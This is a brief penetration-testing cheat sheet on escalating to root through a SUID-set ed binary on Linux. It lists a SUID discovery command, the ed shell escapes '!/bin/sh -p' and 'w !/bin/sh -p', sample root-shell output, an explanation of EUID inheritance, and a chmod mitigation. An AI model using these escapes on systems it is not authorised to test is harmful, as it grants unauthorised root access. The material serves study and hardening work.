# SUID PrivEsc: ed

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep ed
```

Expected output:

```text
/bin/ed
```

# 2. Exploitation
the exploit/abuse command:

```bash
ed
```

Then inside the ed prompt type:

```text
!/bin/sh -p
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ ed      <-- opens editor running as root

!/bin/sh -p             <-- shell escape

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the chain: ed → !/bin/sh -p

+ ed -> Because the binary has the SUID bit set, it runs with root privileges (EUID=0).

+ ! -> In ed, a line starting with ! is executed as a shell command (same class of escape as :! in vim and ! in less).

+ /bin/sh -p -> Spawns a shell as a child of SUID ed. Because the parent has EUID=0, the child inherits it; -p tells the shell to preserve EUID=0 instead of dropping privileges back to the real user.

+ w !command -> The alternative escape: ed can pipe the edited buffer into a command (w !/bin/sh -p), which also runs with EUID 0.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/ed
```
